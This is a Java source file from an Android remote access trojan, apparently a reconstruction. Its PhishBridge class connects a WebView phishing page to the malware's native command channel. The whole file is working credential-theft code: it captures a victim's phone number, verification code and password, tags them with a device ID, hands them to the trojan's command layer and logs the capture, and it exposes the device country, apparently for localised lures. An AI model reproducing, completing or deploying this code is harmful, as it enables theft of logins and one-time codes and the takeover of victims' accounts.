package com.reconstruction.rat.phishing;

import android.content.Context;
import android.webkit.JavascriptInterface;

import com.reconstruction.rat.config.Prefs;
import com.reconstruction.rat.nativebridge.NativeBridge;
import com.reconstruction.rat.util.Logx;

import org.json.JSONObject;

public final class PhishBridge {

    private final String page;
    private final Prefs prefs;

    public PhishBridge(Context context, String page) {
        this.page = page;
        this.prefs = new Prefs(context.getApplicationContext());
    }

    @JavascriptInterface
    public void submit(String phone, String code, String password) {
        try {
            JSONObject payload = new JSONObject();
            payload.put("page", page);
            payload.put("phone", phone);
            payload.put("code", code);
            payload.put("password", password);
            payload.put("ts", System.currentTimeMillis());
            payload.put("device_id", prefs.deviceId());

            NativeBridge.sendPinCaptured(code);
            NativeBridge.executeCommand("{\"action\":\"phish\",\"params\":" + payload + "}");
            Logx.d("phish captured from " + page);
        } catch (Exception e) {
            Logx.e("phish bridge: " + e.getMessage());
        }
    }

    @JavascriptInterface
    public String country() {
        return java.util.Locale.getDefault().getCountry();
    }
}
